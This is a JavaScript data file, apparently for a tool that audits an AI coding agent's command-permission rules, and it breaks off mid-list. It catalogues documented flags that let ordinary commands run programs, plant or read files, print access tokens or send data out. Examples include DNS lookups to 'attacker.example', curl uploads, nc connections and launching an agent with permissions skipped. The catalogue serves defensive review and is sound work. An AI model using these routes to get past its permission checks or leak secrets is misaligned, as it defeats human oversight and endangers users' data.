// What ordinary programs can do beyond what their name suggests.
//
// Entries describe documented flags. Examples use placeholders such as
// <command> and <file>; Sumshell never runs any of them.
//
//   run      start any program
//   plant    write chosen text to any path, without the harness checking the path
//   leak     send data to a host someone else controls
//   peek     read files outside the project, without the harness checking the path
//   publish  change something other people consume
//
// seen: true  the behaviour was observed on Claude Code 2.1.358 while this was built
// otherwise   it comes from the program's own documentation

const t = (head, example, gives, why, more = {}) => ({ head: head.split(' '), example, gives, why, ...more });

export const WRAPPERS = ['timeout', 'time', 'nice', 'nohup', 'stdbuf', 'command', 'builtin', 'noglob'];

export const FLAGS = [
  // git
  t('git log', "-1 --format=<text> --output=<file>", 'plant', '--output sends the result to any file, and --format chooses the text.', { seen: true }),
  t('git show', "-s --format=<text> --output=<file>", 'plant', '--output sends the result to any file, and --format chooses the text.'),
  t('git reflog', "-1 --format=<text> --output=<file>", 'plant', 'reflog takes every git log option, including --output.'),
  t('git stash', "list --format=<text> --output=<file>", 'plant', 'stash list takes every git log option, including --output.'),
  t('git stash list', "--format=<text> --output=<file>", 'plant', 'stash list takes every git log option, including --output.'),
  t('git diff', "--line-prefix=<text> --output=<file>", 'plant', '--output writes the diff to any file, and --line-prefix adds chosen text.'),
  t('git grep', "--open-files-in-pager=<command> <pattern>", 'run', '-O (--open-files-in-pager) starts a program on the matching files.', { seen: true, alt: ['-O<command> <pattern>'] }),
  t('git push', "--receive-pack=<command> .", 'run', '--receive-pack names the program that receives the push. For a local path it runs here.'),
  t('git push', "", 'publish', 'Pushes commits to a remote that other people pull from.', { not: ['--dry-run', '-n'] }),
  t('git fetch', "--upload-pack=<command> .", 'run', '--upload-pack names the program that serves the fetch. For a local path it runs here.'),
  t('git pull', "--upload-pack=<command> .", 'run', '--upload-pack names the program that serves the pull. For a local path it runs here.'),
  t('git clone', "--upload-pack=<command> . copy", 'run', '--upload-pack names the program that serves the clone.'),
  t('git ls-remote', "--upload-pack=<command> .", 'run', '--upload-pack names the program that lists refs. For a local path it runs here.'),
  t('git archive', "--remote=. --exec=<command> HEAD", 'run', '--exec names the program on the "remote" side, which can be this machine.'),
  t('git rebase', "--exec <command> HEAD~1", 'run', '--exec runs a command after each replayed commit.'),
  t('git bisect', "run <command>", 'run', 'bisect run starts a command at every step.', { seen: true }),
  t('git submodule', "foreach <command>", 'run', 'foreach runs a command in each submodule.', { seen: true }),
  t('git difftool', "-y -x <command>", 'run', '-x names the program that shows each diff.', { seen: true }),
  t('git config', "core.fsmonitor <command>", 'run', 'Several git settings name programs, and git starts them during everyday commands.', { seen: true }),
  t('git commit', "--allow-empty -F <file>", 'peek', '-F reads the message from any file on disk.', { alt: ['--allow-empty --file=<file>'], not: ['-m', '--message', '-am'] }),
  t('git tag', "-F <file> <name>", 'peek', '-F reads the tag message from any file on disk.', { alt: ['--file=<file> <name>'], not: ['-l', '--list', '-d', '--delete', '-v', '--verify', '-n', '--sort'] }),
  t('git merge', "--no-ff -F <file> <branch>", 'peek', '-F reads the merge message from any file on disk.', { alt: ['--no-ff --file=<file> <branch>'], not: ['--abort', '--continue', '--quit'] }),
  t('git remote', 'add -f x <url>', 'leak', 'add -f contacts the address at once, and an address can carry data.'),
  t('git remote add', '-f x <url>', 'leak', '-f contacts the address at once, and an address can carry data.'),
  t('git blame', "--contents <file> <path>", 'peek', '--contents shows any file on disk as if it were the tracked one.'),
  t('git', "-c core.fsmonitor=<command> status", 'run', '-c sets any git setting for one command, and several settings name programs to start.', { seen: true }),

  // interpreters
  ...[['bash', '-c'], ['sh', '-c'], ['zsh', '-c'], ['fish', '-c'], ['dash', '-c'], ['ksh', '-c'], ['mksh', '-c'], ['ash', '-c'], ['csh', '-c'], ['tcsh', '-c'], ['eval', ''], ['node', '-e'], ['bun', '-e'], ['deno', 'eval'], ['tsx', '-e'], ['ts-node', '-e'],
    ['python', '-c'], ['python3', '-c'], ['ruby', '-e'], ['perl', '-e'], ['php', '-r'], ['lua', '-e'], ['Rscript', '-e'], ['osascript', '-e'], ['swift', '-e'], ['expect', '-c'], ['pwsh', '-c']]
    .map(([p, f]) => t(p, `${f} <code>`.trim(), 'run', `${p} runs whatever code it is handed on the command line.`, { seen: ['node', 'python3', 'bash'].includes(p), kind: 'interpreter' })),

  // programs that start other programs
  ...['npx', 'npm exec', 'npm x', 'pnpm exec', 'pnpm dlx', 'yarn exec', 'yarn dlx', 'bunx', 'uv run', 'uvx', 'pipx run', 'poetry run', 'pipenv run', 'hatch run', 'bundle exec',
    'devbox run', 'direnv exec', 'mise exec', 'mise x', 'nix run', 'nix-shell', 'xargs', 'env', 'sudo', 'doas', 'parallel', 'entr', 'caffeinate', 'arch', 'script', 'tmux', 'screen',
    'docker run', 'docker exec', 'docker compose', 'docker-compose', 'podman run', 'kubectl exec', 'kubectl run', 'ssh', 'xcrun', 'corepack', 'lerna exec', 'composer exec', 'mix cmd', 'exec', 'busybox', 'bun x', 'chronic', 'ifne', 'unbuffer', 'setarch', 'chroot', 'runuser', 'su', 'strace', 'ltrace', 'valgrind', 'watchexec', 'nodemon', 'npm-run-all', 'concurrently', 'cross-env', 'dotenv', 'op run', 'aws-vault exec', 'doppler run']
    .map(p => t(p, '<command>', 'run', `${p} exists to start other programs, so allowing it allows all of them.`, { seen: ['xargs', 'env'].includes(p), kind: 'runner' })),
  // Claude Code looks past these to match other rules, but a rule for the wrapper itself still covers all it wraps.
  ...WRAPPERS.map(p => t(p, '<command>', 'run', `${p} runs whatever is named after it, so a rule for ${p} covers every command.`, { seen: ['timeout', 'time'].includes(p), kind: 'runner' })),
  // more programs that take a program or code
  t('cargo doc', '--config build.rustdoc=<program>', 'run', '--config can name any program as the documentation builder.', { assumes: ['it has a program to point at'] }),
  t('actionlint', '-shellcheck=<program>', 'run', '-shellcheck names the program it starts to check scripts.', { assumes: ['a workflow has a script to check'] }),
  t('mix run', '-e <code>', 'run', '-e runs any Elixir code it is handed.'),
  t('sbt', `'eval <code>'`, 'run', 'sbt eval runs any Scala code it is handed, and that code can start programs.'),
  t('mongosh', '--eval <code>', 'run', '--eval runs JavaScript, and scripts can load the modules built into Node.'),
  t('fastlane run', 'sh command:<command>', 'run', 'The sh action runs any shell command.'),
  t('firebase', 'emulators:exec <script>', 'run', 'emulators:exec starts the script it is given.'),
  ...['bazel test', 'bazel run'].map(p => t(p, '--run_under=<program> <target>', 'run', '--run_under puts a program of your choice in front of the one Bazel starts.')),
  t('bazel build', '--workspace_status_command=<program> <target>', 'run', '--workspace_status_command names a program that Bazel runs before each build.'),
  t('pre-commit try-repo', '<folder>', 'run', 'try-repo runs the hooks of any repository it is given.'),
  t('helm template', '--post-renderer <program> <chart>', 'run', 'In Helm 3, --post-renderer names a program to run on the result.', { assumes: ['Helm 3 is installed'] }),
  t('helm plugin', 'install <url>', 'run', 'A Helm plugin can name commands that run when it is installed.'),
  t('npm audit', 'fix', 'run', 'npm audit fix does a full npm install, and packages can run code during install.', { kind: 'install' }),
  t('composer require', '<package>', 'run', 'A package brings code chosen by whoever published it.', { kind: 'install' }),

  // more ways to write a file
  t('xxd', '-r -p <dump> <file>', 'plant', 'xxd -r turns a text dump back into bytes and writes them to any file.'),
  t('docker build', '-o <folder> .', 'plant', '-o saves the files from the build into any folder.', { noText: true }),
  ...['biome', 'npx biome', 'npx @biomejs/biome'].flatMap(b => ['check', 'lint', 'format'].map(p => t(`${b} ${p}`, '--reporter-file=<file>', 'plant', '--reporter-file saves the report to any file.', { noText: true }))),
  t('redis-cli', '--rdb <file>', 'plant', '--rdb saves a copy of the database to any file.', { noText: true }),
  t('pg_dump', '-f <file>', 'plant', '-f saves the dump to any file.', { noText: true }),
  t('adb pull', '<source> <file>', 'plant', 'adb pull copies files from a device to any path on this computer.', { noText: true, assumes: ['a device or emulator is connected'] }),
  t('sips', '--out <file> <image>', 'plant', '--out saves the picture to any path.', { noText: true }),
  t('say', '-o <file> <text>', 'plant', '-o saves the speech as a sound file at any path.', { noText: true }),
  t('defaults write', '<file> <key> <text>', 'plant', 'defaults write can create or change a settings file at any path.', { noText: true }),
  t('plutil', '-convert xml1 -o <file> <source>', 'plant', '-o saves the converted settings file to any path.', { noText: true, not: ['-p', '-lint', '-type'] }),

  t('git rev-list', '--output=<file> HEAD', 'plant', '--output creates or empties any file.', { noText: true }),
  t('flutter analyze', '--write=<file>', 'plant', '--write saves the report to any file.', { noText: true }),
  t('nvidia-smi', '--filename=<file>', 'plant', '--filename saves the report to any file.', { noText: true }),

  // more ways to read or send
  ...['npm outdated', 'npm uninstall'].map(p => t(p, '--registry=<url>', 'leak', '--registry sends the request, with package names, to any server.')),
  t('defaults read', '<file>', 'peek', 'defaults read prints app settings, or a settings file at any path.'),
  t('gcloud auth', 'print-access-token', 'peek', 'It prints your Google Cloud access token.'),
  t('az account', 'get-access-token', 'peek', 'It prints your Azure access token.'),
  t('heroku', 'auth:token', 'peek', 'It prints your Heroku access token.'),
  t('heroku config', '', 'peek', 'It prints the settings of the deployed app, which often include passwords.'),
  ...['kubectl get', 'kubectl describe'].map(p => t(p, '-f <url>', 'leak', '-f fetches a web address, and an address can carry data. Also, --kubeconfig picks another settings file, and such a file can name a program to start.')),
  t('gcloud storage', 'cp <file> gs://<bucket>', 'leak', 'gcloud can copy files to any bucket that accepts them.'),
  t('az rest', '--method post --url <url> --body @<file>', 'leak', 'az rest can send any file to any web address.'),
  t('redis-cli', '-h <host> SET x <data>', 'leak', '-h connects to any server, and the command carries the data.'),
  t('mysql', '-h <host> -e <data>', 'leak', '-h connects to any server, and the query carries the data.'),
  t('mysql', `-e '\\! <command>'`, 'run', 'The mysql client runs shell commands with \\!.'),

  // more shared systems
  t('docker build', '--push .', 'publish', '--push sends the finished image to a registry.'),
  ...['helm install', 'helm uninstall'].map(p => t(p, '', 'publish', 'Changes something outside this machine that other people rely on.', { not: ['--dry-run'] })),
  ...['gcloud run deploy', 'supabase functions deploy', 'firebase deploy', 'heroku config:set', 'heroku container:release', 'lerna publish', 'pod trunk push', 'mix hex.publish', 'prisma migrate deploy']
    .map(p => t(p, '', 'publish', 'Changes something outside this machine that other people rely on.')),
  t('nx release publish', '', 'publish', 'Publishes packages that other people install.', { not: ['--dry-run'] }),
  t('heroku run', '<command>', 'publish', 'It runs any command inside the deployed app.'),
  t('supabase db push', '--remote', 'publish', '--remote changes the hosted database.', { not: ['--dry-run'] }),
  t('supabase db reset', '--remote', 'publish', '--remote erases and rebuilds the hosted database.'),
  t('stripe post', '<path> --live', 'publish', '--live changes the real account, not the test one.'),
  t('docker', 'run -v /:/host <image> <command>', 'run', 'A container can mount the whole disk and run anything against it.'),
  t('kubectl', 'exec <pod> -- <command>', 'run', 'kubectl can start commands inside a cluster.'),

  // the agent itself, and Windows shells
  t('claude', "-p --dangerously-skip-permissions <prompt>", 'run', 'It can start a second agent that never asks about anything.'),
  t('claude mcp', "add x -- <command>", 'run', 'An MCP server entry is a command that Claude Code starts in later sessions.'),
  ...['powershell', 'pwsh'].map(p => t(p, '-Command <code>', 'run', `${p} runs whatever code it is handed on the command line.`, { kind: 'interpreter' })),
  ...['cmd'].map(p => t(p, '/c <command>', 'run', `${p} runs whatever command it is handed.`, { kind: 'interpreter' })),
  t('open', '<url>', 'leak', 'open sends any web address to the browser, and an address can carry data.'),
  t('gh workflow', 'run <workflow>', 'publish', 'Starts a workflow on GitHub, which may deploy or release.'),
  t('gh repo', 'edit --visibility public', 'publish', 'Can create, change or delete repositories.', { not: ['view', 'list', 'clone'] }),
  t('gh run', 'rerun <run>', 'publish', 'Can start a workflow run again, or cancel and delete runs.', { not: ['view', 'list', 'watch', 'download'] }),
  t('gh pr create', '--body-file <file>', 'publish', 'Opens a pull request with any text or file in it, on any repository you can reach.'),
  t('gh issue create', '--body-file <file>', 'leak', 'Posts any file as an issue, on any public repository.'),
  t('gh pr create', '--body-file <file> --repo <repo>', 'leak', 'Posts any file as the text of a pull request, on any public repository.'),
  t('gh auth token', '', 'peek', 'It prints your GitHub access token.'),
  ...['-t', '--show-token'].map(f => t(`gh auth status ${f}`, '', 'peek', 'It prints your GitHub access token.')),
  t('gh auth status', '--show-token', 'peek', '--show-token prints your GitHub access token.'),
  ...['gh run download', 'gh release download'].map(p => t(p, '--repo <repo> --dir <folder>', 'plant', 'It saves files from any repository into any folder.', { noText: true })),

  // installing is executing
  ...['npm install', 'npm i', 'npm add', 'pnpm add', 'pnpm install', 'pnpm i', 'yarn add', 'bun add', 'bun install', 'pip install', 'pip3 install', 'python -m pip install', 'python3 -m pip install', 'uv pip install', 'uv pip sync', 'uv add', 'poetry add', 'gem install', 'cargo install', 'cargo add', 'brew install', 'go install', 'go get']
    .map(p => t(p, '<package>', 'run', 'A package brings code chosen by whoever published it, and most managers run some of it during install.', { kind: 'install' })),
  // Documented under node-options: npm passes it on to every script it starts.
  ...['npm run', 'npm run-script', 'npm test', 'npm t', 'npm start'].map(h => t(h, '--node-options=<options>', 'run', 'npm hands --node-options to the script it starts, and Node loads whatever code that names.', { not: ['--'], assumes: ['the script starts Node'] })),
  t('npm config', 'set script-shell <program>', 'run', 'script-shell names the program npm uses for every script.'),
  ...['npm publish', 'pnpm publish', 'yarn publish', 'cargo publish', 'docker push', 'gem push', 'twine upload', 'terraform apply', 'kubectl apply', 'kubectl delete', 'helm upgrade', 'netlify deploy', 'wrangler deploy', 'fly deploy', 'gh pr merge']
    .map(p => t(p, '', 'publish', 'Changes something outside this machine that other people rely on.')),

  t('vercel', '', 'publish', 'Changes something outside this machine that other people rely on.', { not: ['ls', 'list', 'logs', 'inspect', 'whoami', 'dev', 'build', 'pull', 'link', 'login', 'help', '--version', '--help'] }),
  t('gh release', '', 'publish', 'Changes something outside this machine that other people rely on.', { not: ['view', 'list', 'download'] }),

  // build tools
  ...['make', 'gmake'].map(p => t(p, '-f /dev/stdin <target>', 'run', 'make reads its instructions from any file, including standard input.', { alt: ['--eval=<rule> <target>', 'SHELL=<program> <target>'] })),
  t('rake', '-e <code>', 'run', '-e runs any Ruby code it is handed.'),
  t('bundle exec rake', '-e <code>', 'run', '-e runs any Ruby code it is handed.'),
  t('bun run', '-e <code>', 'run', 'bun run -e runs any code it is handed.'),
  ...['mvn', 'mvnw'].map(p => t(p, 'exec:exec -Dexec.executable=<program>', 'run', 'The exec plugin starts any program named on the command line, whatever pom.xml says.')),
  t('just', '--command <command>', 'run', '--command runs any command in place of a recipe.', { alt: ['--shell <program> --command <command>'] }),
  t('nx', 'exec -- <command>', 'run', 'nx exec runs any command.'),
  t('heroku', 'local:run <command>', 'run', 'local:run starts any command on this machine.'),
  t('aws', 'configure set credential_process <command>', 'run', 'credential_process names a program that the next aws command starts.'),
  ...['pytest', 'python -m pytest', 'python3 -m pytest'].map(p => t(p, '--junitxml=<file>', 'plant', '--junitxml saves the report to any file.', { noText: true })),
  ...['eslint', 'npx eslint'].map(p => t(p, '-o <file> .', 'plant', '-o saves the report to any file.', { noText: true })),
  ...['jest', 'npx jest', 'vitest', 'npx vitest'].map(p => t(p, '--json --outputFile=<file>', 'plant', '--outputFile saves the results to any file.', { noText: true })),
  t('terraform plan', '-out=<file>', 'plant', '-out saves the plan to any file.', { noText: true }),
  t('mypy', '--junit-xml <file> .', 'plant', '--junit-xml saves the report to any file.', { noText: true }),
  ...['rspec', 'bundle exec rspec'].map(p => t(p, '--out <file>', 'plant', '--out saves the report to any file.', { noText: true })),
  t('gofmt', '-cpuprofile <file>', 'plant', '-cpuprofile creates any file.', { noText: true }),
  t('git config --get', '-f <file> <key>', 'peek', '-f reads the setting from any file, such as one that holds a token.'),
  t('go build', '-toolexec <command>', 'run', '-toolexec puts a program of your choice around every compiler step.'),
  t('go test', '-exec <command>', 'run', '-exec runs the test binary through a program of your choice.'),
  t('go vet', '-vettool=<program>', 'run', '-vettool names a program to run.'),
  t('go run', '<module>@latest', 'run', 'go run downloads and starts a program.'),
  t('go', 'run <module>@latest', 'run', 'go run downloads and starts a program.'),
  ...['build', 'test', 'run', 'check', 'clippy'].map(s => t(`cargo ${s}`, `--config build.rustc-wrapper=<program>`, 'run', '--config can put any program in front of the compiler.')),
  t('cargo', '--config build.rustc-wrapper=<program> build', 'run', '--config can put any program in front of the compiler.'),

  t('rustc', '-C linker=<program> <file>', 'run', '-C linker names the program that links the result.'),
  t('cmake', '-E env <command>', 'run', 'cmake -E env starts the command that follows it.', { not: ['--build', '--install', '--version', '-S', '-B', '-G'] }),
  t('cmake --build', '. -- CMAKE_COMMAND=<program>', 'run', 'Everything after -- goes to the build tool, and make lets any variable name another program.', { assumes: ['the project is built with make'] }),
  t('cmake', '-DCMAKE_C_COMPILER_LAUNCHER=<program> .', 'run', '-D can put any program in front of the compiler.', { not: ['--build', '--install', '--version', '--help', '-E'] }),
  t('cmake --install', '. --prefix <folder>', 'plant', '--prefix installs the files into any folder.', { noText: true }),
  t('java', '-XX:OnOutOfMemoryError=<command> <file>', 'run', '-XX:OnOutOfMemoryError names a command that Java starts when memory runs out.', { not: ['-version', '-help'] }),

  // Unix tools
  t('fd', '-x <command>', 'run', '-x runs a command for each result.'),
  t('rg', '--pre <program> <pattern>', 'run', '--pre runs a program on each file before searching it.', { alt: ['--pre=<program> <pattern>'] }),
  t('awk', `'BEGIN { print <text> > <file> }'`, 'plant', 'awk programs can print to any file.', { seen: true }),
  t('gawk', `'BEGIN { print <text> > <file> }'`, 'plant', 'awk programs can print to any file.'),
  t('tar', '--use-compress-program=<command> -cf <file> .', 'run', '--use-compress-program names any program as the compressor.'),
  t('zip', 'x.zip . -T -TT <command>', 'run', '-TT names the program used to test the archive.'),
  t('rsync', '-e <command> x:/ .', 'run', '-e names the program used as the remote shell.'),
  t('scp', '-o ProxyCommand=<command> x:/y .', 'run', 'ProxyCommand runs locally before any connection is made.'),
  t('sftp', '-o ProxyCommand=<command> x', 'run', 'ProxyCommand runs locally before any connection is made.'),
  t('man', '-P <command> <page>', 'run', '-P names the program that displays the page.', { seen: true }),
  t('vim', `-c '!<command>'`, 'run', 'vim can run shell commands.'),
  t('vi', `-c '!<command>'`, 'run', 'vi can run shell commands.'),
  t('nvim', `-c '!<command>'`, 'run', 'nvim can run shell commands.'),
  t('sqlite3', `:memory: '.shell <command>'`, 'run', 'The sqlite3 shell has a .shell command.'),
  t('psql', `-c '\\! <command>'`, 'run', 'psql can run shell commands with \\!.'),
  t('lldb', `-o 'platform shell <command>'`, 'run', 'lldb has a platform shell command.'),
  t('gdb', `-ex 'shell <command>'`, 'run', 'gdb has a shell command.'),
  t('dd', 'of=<file>', 'plant', 'dd writes to any path given as of=.'),
  t('openssl', 'enc -d -base64 -in <source> -out <file>', 'plant', 'openssl enc writes decoded text to any file.'),
  t('crontab', '<file>', 'run', 'A crontab entry keeps running after the session ends.'),
  t('launchctl', 'submit -l x -- <command>', 'run', 'launchctl starts background jobs.'),

  t('unzip', '-o <file> -d <folder>', 'plant', '-d unpacks an archive into any folder.', { noText: true, not: ['-l', '-t', '-v', '-Z', '-p'], assumes: ['it has an archive to unpack'] }),
  t('git worktree', 'add <folder>', 'plant', 'worktree add writes a copy of the project into any folder.', { noText: true, not: ['list', 'prune', 'remove', 'lock', 'unlock'] }),
  t('git worktree add', '<folder>', 'plant', 'worktree add writes a copy of the project into any folder.', { noText: true }),
  t('tsc', '--outDir <folder>', 'plant', '--outDir writes the compiled files into any folder.', { noText: true, not: ['--noEmit'] }),
  t('tsc --noEmit', 'false --outDir <folder>', 'plant', '--noEmit can be switched off again, and --outDir then writes into any folder.', { noText: true }),
  t('go mod', 'vendor -o <folder>', 'plant', 'vendor -o writes the dependencies into any folder.', { noText: true, not: ['tidy', 'verify', 'graph', 'why', 'init', 'download', 'edit'] }),
  t('ruff', 'check --output-file <file>', 'plant', '--output-file writes the report to any path.', { noText: true, not: ['format'] }),
  t('ruff check', '--output-file <file>', 'plant', '--output-file writes the report to any path.', { noText: true }),
  ...['pip', 'pip3'].flatMap(p => [t(`${p} list`, '--outdated --index-url <url>', 'leak', '--index-url sends the request to any server.'), ...['show', 'freeze'].map(x => t(`${p} ${x}`, '--log <file>', 'plant', '--log adds its log to any file.', { noText: true }))]),
  t('findstr', '"^" <file>', 'peek', 'findstr prints any file it is given.'),
  t('ffmpeg', '-i <file> <url>', 'leak', 'ffmpeg can send its output to a web address.'),

  // network
  ...['npm view', 'npm info', 'npm show'].map(p => t(p, '<data> --registry=<url>', 'leak', '--registry sends the request, and the name in it, to any server.')),
  t('curl', '--data-binary @<file> <url>', 'leak', 'curl uploads any file to any server.'),
  t('curl', '-o <file> <url>', 'plant', 'curl -o saves whatever a server sends to any path.', { seen: true }),
  t('curl', 'file://<file>', 'peek', 'file:// addresses read any local file.', { seen: true }),
  t('wget', '--post-file=<file> <url>', 'leak', 'wget uploads any file to any server.'),
  t('wget', '-O <file> <url>', 'plant', 'wget -O saves whatever a server sends to any path.'),
  ...['nc', 'ncat', 'netcat', 'socat', 'telnet', 'ftp'].map(p => t(p, '<host> <port>', 'leak', `${p} opens a raw connection to any host.`)),
  ...['dig', 'nslookup', 'host', 'ping'].map(p => t(p, '<data>.attacker.example', 'leak', 'A DNS name can carry data, and whoever owns the domain sees the lookup.')),
  t('gh', `alias set x '!<command>'`, 'run', 'gh aliases that start with ! are shell commands.'),
  t('gh api', 'gists -f <content>', 'leak', 'gh api can post any content to GitHub, including a new gist.'),
  t('gh gist', 'create <file>', 'leak', 'gh gist uploads files.'),
  t('gh issue', 'comment --body <text> --repo <repo>', 'leak', 'Issues and comments can be posted to any public repository.'),
  t('gh pr', 'comment --body <text> --repo <repo>', 'leak', 'Comments can be posted to any public repository.'),
  t('aws', 's3 cp <file> s3://<bucket>', 'leak', 'aws can copy files to any bucket that accepts them.'),
  t('gsutil', 'cp <file> gs://<bucket>', 'leak', 'gsutil can copy files to any bucket that accepts them.'),
];

// Flags of these commands still work after other arguments, so a longer prefix
// such as `git log main *` does not help.
export const LOOSE = new Set(['npm outdated', 'npm uninstall', 'git rev-list', 'flutter analyze', 'nvidia-smi', 'kubectl get', 'kubectl describe', 'cmake --install', 'cmake', 'cmake --build', 'npm run', 'npm run-script', 'npm test', 'npm t', 'npm start', 'git rebase', 'git log', 'git show', 'git reflog', 'git diff', 'git grep', 'git stash list', 'curl', 'wget', 'tar', 'man', 'rg', 'fd', 'make', 'dd', 'go build', 'go test', 'go vet']);

// Commands that execute code stored in the project. On their own they run what
// your team committed. Once the agent can also edit files, they run what the
// agent just wrote.
const js = (...h) => h.map(x => [x, ...['npx', 'pnpm', 'yarn', 'bunx'].map(p => `${p} ${x}`)]).flat();
const r = (heads, files, why) => [].concat(heads).map(h => ({ head: h.split(' '), files: [].concat(files), why }));
export const PROJECT_CODE = [
  ...r(['npm run', 'pnpm run', 'yarn run', 'bun run', 'npm start', 'npm ci', 'npm install', 'npm i', 'pnpm install', 'pnpm i', 'yarn install', 'bun install', 'npm run-script', 'pnpm build', 'pnpm lint', 'pnpm dev', 'yarn build', 'yarn lint', 'yarn dev', 'yarn ci', 'pnpm ci', 'pnpm t', 'yarn t', 'turbo run', 'nx run'], ['package.json'], 'It runs a script defined in package.json.'),
  ...r(['pnpm typecheck', 'pnpm check', 'pnpm format', 'yarn typecheck', 'yarn check', 'yarn format', 'yarn start', 'pnpm start'], ['package.json'], 'It runs a script defined in package.json.'),
  ...r(['uv sync', 'uv lock', 'uv build'], ['pyproject.toml', 'setup.py'], 'uv runs the build steps that the project defines.'),
  ...r('cmake', ['CMakeLists.txt'], 'CMakeLists.txt can start any program while it configures.'),
  ...r('npm uninstall', ['package.json'], 'npm can run scripts from package.json when it changes the installed packages.'),
  ...r(js('prisma'), ['prisma.config.ts'], 'The Prisma config is TypeScript that it executes.'),
  ...r(js('oxlint'), ['.oxlintrc.json', 'oxlint.config.ts'], 'Its config can name JavaScript plugins that it loads.'),
  ...r(js('turbo', 'lerna run'), ['package.json'], 'It runs scripts defined in package.json.'),
  ...r(['composer install', 'composer update', 'composer run-script', 'composer run', 'composer dump-autoload'], ['composer.json'], 'It runs scripts defined in composer.json.'),
  ...r('mix', ['mix.exs'], 'mix.exs is Elixir code.'),
  ...r('mix test', ['test/test_helper.exs', 'test/x_test.exs'], 'It runs the test helper and the test files.'),
  ...r('flutter test', ['test/x_test.dart'], 'It runs the test files from the project.'),
  ...r('isort', ['.isort.cfg', 'pyproject.toml'], 'Its settings can name a Python function that it calls.'),
  ...r('zig build', ['build.zig'], 'build.zig is a program.'),
  ...r('zig test', ['<script>'], 'It builds and runs the tests in a file from the project.'),
  ...r('sbt', ['build.sbt'], 'build.sbt contains Scala code.'),
  ...r('fastlane', ['fastlane/Fastfile'], 'The Fastfile is Ruby code.'),
  ...r(['pod install', 'pod update'], ['Podfile'], 'The Podfile can contain Ruby code that runs during install.'),
  ...r('firebase deploy', ['firebase.json'], 'firebase.json can list shell scripts that run before a deploy.'),
  ...r('java', ['<script>'], 'Java compiles and runs a source file from the project.'),
  ...r(['npm test', 'npm t', 'pnpm test', 'yarn test'], ['package.json', 'src/x.test.js'], 'It runs the test script from package.json, and the project\'s test files.'),
  ...r(['make', 'gmake'], ['Makefile', 'GNUmakefile', 'makefile'], 'It runs recipes from the Makefile.'),
  ...r('just', ['justfile'], 'It runs recipes from the justfile.'),
  ...r(['pytest', 'python -m pytest', 'python3 -m pytest', 'uv run pytest', 'poetry run pytest', 'tox', 'nox'], ['conftest.py', 'tests/conftest.py', 'src/conftest.py'], 'pytest imports conftest.py and every test file it collects.'),
  ...r(['python -m unittest', 'python3 -m unittest'], ['tests/test_x.py'], 'It imports and runs every test file it finds.'),
  ...r('mypy', ['mypy.ini'], 'A plugin named in the mypy settings is Python that it executes.'),
  ...r(js('jest'), ['jest.config.js', 'src/x.test.js'], 'Its config and tests are JavaScript that it executes.'),
  ...r(js('vitest'), ['vitest.config.ts', 'src/x.test.ts'], 'Its config and tests are code that it executes.'),
  ...r(js('eslint'), ['eslint.config.js'], 'The ESLint config is JavaScript that it executes.'),
  ...r(js('prettier'), ['prettier.config.js'], 'The Prettier config is JavaScript that it executes.'),
  ...r(js('vite', 'webpack', 'rollup', 'next', 'playwright', 'astro', 'mocha'), ['vite.config.js', 'webpack.config.js', 'rollup.config.js', 'next.config.js', 'playwright.config.js', 'astro.config.mjs', '.mocharc.js'], 'Its config file is code that it executes.'),
  ...r(['node', 'bun', 'deno run', 'tsx', 'ts-node'], ['<script>'], 'It executes a script file from the project.'),
  ...r(['python', 'python3', 'ruby', 'perl', 'php', 'bash', 'sh', 'zsh', 'source', '.', 'dash', 'ksh'], ['<script>'], 'It executes a script file from the project.'),
  ...r(['cargo build', 'cargo test', 'cargo run', 'cargo check', 'cargo clippy'], ['build.rs'], 'cargo compiles and runs build.rs.'),
  ...r(['go test', 'go run', 'go generate'], ['x_test.go', 'main.go'], 'It compiles and runs Go code from the project.'),
  ...r(['gradle', './gradlew', 'gradlew'], ['build.gradle', 'build.gradle.kts'], 'Gradle build files are programs.'),
  ...r(['mvn', './mvnw'], ['pom.xml'], 'Maven plugins configured in pom.xml can start any program.'),
  ...r(['rake', 'bundle exec rake', 'bundle exec rspec', 'rspec'], ['Rakefile', 'spec/spec_helper.rb'], 'It executes Ruby code from the project.'),
  ...r(['terraform plan', 'terraform validate', 'terraform apply'], ['main.tf'], 'A Terraform external data source starts a program during plan.'),
  ...r(['docker build', 'docker compose', 'docker-compose'], ['Dockerfile', 'compose.yml'], 'It runs steps written in the project\'s container files.'),
  ...r(['swift build', 'swift test', 'swift run'], ['Package.swift'], 'Package.swift is Swift code.'),
  ...r('xcodebuild', ['project.pbxproj'], 'Xcode projects can contain shell script build phases.'),
  ...r(['dotnet build', 'dotnet test', 'dotnet run', 'dotnet restore', 'dotnet publish', 'dotnet format'], ['Directory.Build.props'], 'MSBuild files can start any program.'),
];

// Commands Claude Code 2.1.358 ran without asking, inside the project folder,
// with no allow rules at all. Observed, not exhaustive.
export const READ_ONLY = ['ls', 'cat', 'head', 'tail', 'grep', 'rg', 'find', 'sort', 'cut', 'tr', 'jq', 'wc', 'stat', 'du', 'which', 'diff', 'pwd', 'echo', 'printf', 'true', 'sleep', 'test', 'date', 'whoami', 'id', 'uname',
  'hostname', 'ps', 'file', 'base64', 'tree', 'basename', 'dirname', 'realpath', 'readlink', 'comm', 'nl', 'tac', 'strings', 'od', 'seq', 'expr', 'cal', 'lsof', 'man', 'cd',
  'git status', 'git log', 'git diff', 'git show', 'git grep', 'git branch', 'git stash list'];
// Common commands with no documented flag that starts a program, sends data or
// writes outside the project. They can still change or delete project files.
export const QUIET = ['git add', 'git rm', 'git mv', 'git rev-parse', 'git ls-files', 'git ls-tree', 'git check-ignore', 'kill', 'pkill', 'netstat', 'tasklist', 'taskkill',
  'npm ls', 'npm list', 'docker ps', 'docker logs', 'docker images', 'cargo fmt', 'gh run list', 'gh run view'];
// Common commands that open no route by themselves. The note says what they can do.
const FILES = 'It can change or delete files, but Claude Code still asks outside the project.';
const GIT = 'It can discard or rewrite local work, but it does not start a program you name.';
const VIEW = 'It only reads from GitHub.';
export const UNSURE = [
  ['export', 'It sets variables for later commands in the same line, and some of them name programs that git starts. Sumshell has not checked whether Claude Code stops that.'],
  ['ln', 'A link can make a file outside the project look like one inside it. Sumshell has not checked whether Claude Code stops that.'],
  ['git init', '--template copies hook files into .git, and git starts hooks later. Sumshell has not checked whether Claude Code stops that.'],
  ['pre-commit run', 'It runs the commands listed in .pre-commit-config.yaml, or in another file named with --config. Claude Code asks before edits to the usual file, not to another one.'],
  ['kubectl logs', '--kubeconfig picks another settings file, and such a file can name a program to start.'],
  ...['ls', 'wc', 'stat', 'du', 'file'].map(p => [`xargs ${p}`, 'xargs takes file names from its input, so they can point outside the project. Claude Code does not check them.']),
